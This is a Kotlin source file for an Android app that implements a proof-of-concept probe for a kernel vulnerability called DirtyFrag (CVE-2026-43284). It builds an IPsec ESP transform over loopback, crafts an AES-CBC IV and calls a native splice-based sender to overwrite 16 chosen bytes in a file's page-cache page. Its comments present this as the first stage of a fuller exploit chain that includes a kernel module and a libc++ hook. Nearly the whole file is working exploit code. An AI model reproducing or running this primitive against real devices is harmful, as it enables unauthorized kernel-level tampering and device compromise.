package io.github.ghostlock.dace

import android.content.Context
import android.net.IpSecAlgorithm
import android.net.IpSecManager
import android.net.IpSecTransform
import android.util.Log
import java.io.File
import java.io.RandomAccessFile
import java.net.DatagramSocket
import java.net.InetAddress
import java.security.SecureRandom
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec

/**
 * DirtyFrag (CVE-2026-43284) probe.
 *
 * The point of this class is to answer ONE question with a machine-checkable
 * result, before any of the expensive parts (crash_dump bridge, kernel module,
 * libc++ hook) are ported to this device:
 *
 *     can an ordinary app on dace turn a read-only file's page-cache page into
 *     a writable buffer, using only IpSecManager and splice()?
 *
 * It writes 16 controlled bytes over the first block of a file the app itself
 * owns, then re-reads the file.  If [probe] reports ok=true, the primitive is
 * live on this kernel and the rest of the chain is engineering rather than
 * uncertainty.
 *
 * Why no CAP_NET_ADMIN: the SA is installed by netd on our behalf through
 * IpSecManager.buildTransportModeTransform(); the app only ever touches its own
 * UDP socket.  That is what makes this route interesting on a device where
 * untrusted_app and shell both have CAP_NET_ADMIN outside their bounding set.
 */
object DirtyFrag {
    private const val TAG = "GhostLockDF"

    init {
        runCatching { System.loadLibrary("ghostlock") }
            .onFailure { Log.e(TAG, "loadLibrary(ghostlock): $it") }
    }

    private external fun nativeSendEsp(
        encapPort: Int,
        spi: Int,
        senderPort: Int,
        path: String,
        offset: Int,
        iv: ByteArray,
    ): Int

    /** 16 bytes, exactly one AES block. */
    private val DESIRED = "DIRTYFRAG-PROBE!".toByteArray(Charsets.US_ASCII).also {
        require(it.size == 16) { "desired must be 16 bytes, was ${it.size}" }
    }

    /**
     * Run the whole probe and return a single line that can be grepped out of
     * logcat, e.g.
     *
     *   df-probe rc=0 old=4141... after=444952... ok=true
     */
    fun probe(ctx: Context): String {
        val f = File(ctx.filesDir, "dftest.bin")
        // 64 KiB, and we patch 8 KiB in: a small file on this device lives
        // INLINE in the f2fs inode (mount shows inline_data), where there is no
        // page-cache page to splice -- measured 21:05, splice() -> EINVAL at
        // offset 0 of a 4 KiB file.  Past the inline limit the file is
        // block-mapped and splice works.
        val OFF = 8192
        f.writeBytes(ByteArray(65536) { 0x41 })
        RandomAccessFile(f, "r").use {
            it.seek(OFF.toLong())
            it.readFully(ByteArray(16))
        }

        var encap: IpSecManager.UdpEncapsulationSocket? = null
        var spiObj: IpSecManager.SecurityParameterIndex? = null
        var transform: IpSecTransform? = null
        try {
            val ipsec = ctx.getSystemService(Context.IPSEC_SERVICE) as IpSecManager
            val loopback = InetAddress.getByName("127.0.0.1")
            encap = ipsec.openUdpEncapsulationSocket()
            spiObj = ipsec.allocateSecurityParameterIndex(loopback)

            val key = ByteArray(32).also { SecureRandom().nextBytes(it) }
            // A free UDP port for the sender; the transform is bound to it so
            // the kernel accepts the encapsulated packet as coming from the SA.
            val senderPort = DatagramSocket(0).use { it.localPort }

            transform = IpSecTransform.Builder(ctx)
                .setEncryption(IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, key))
                .setIpv4Encapsulation(encap, senderPort)
                .buildTransportModeTransform(loopback, spiObj)

            val old = ByteArray(16)
            RandomAccessFile(f, "r").use { it.seek(OFF.toLong()); it.readFully(old) }

            // Decryption is P = D(C) xor IV.  Send C = the file's current block
            // and choose IV = D(C) xor desired, and the plaintext written in
            // place is exactly `desired` -- no need to know anything else.
            val aes = Cipher.getInstance("AES/ECB/NoPadding")
            aes.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"))
            val d = aes.doFinal(old)
            val iv = ByteArray(16) { (d[it].toInt() xor DESIRED[it].toInt()).toByte() }

            val rc = nativeSendEsp(encap.port, spiObj.spi, senderPort, f.absolutePath, OFF, iv)
            Thread.sleep(250)

            val after = ByteArray(16)
            RandomAccessFile(f, "r").use { it.seek(OFF.toLong()); it.readFully(after) }
            val ok = after.contentEquals(DESIRED)
            val line = "df-probe rc=$rc old=${hex(old)} after=${hex(after)} ok=$ok"
            Log.i(TAG, line)
            return line
        } catch (t: Throwable) {
            val line = "df-probe failed: ${t.javaClass.simpleName}: ${t.message}"
            Log.e(TAG, line, t)
            return line
        } finally {
            runCatching { transform?.close() }
            runCatching { spiObj?.close() }
            runCatching { encap?.close() }
        }
    }

    private fun hex(b: ByteArray): String {
        val sb = StringBuilder(b.size * 2)
        for (x in b) sb.append(String.format("%02x", x))
        return sb.toString()
    }
}
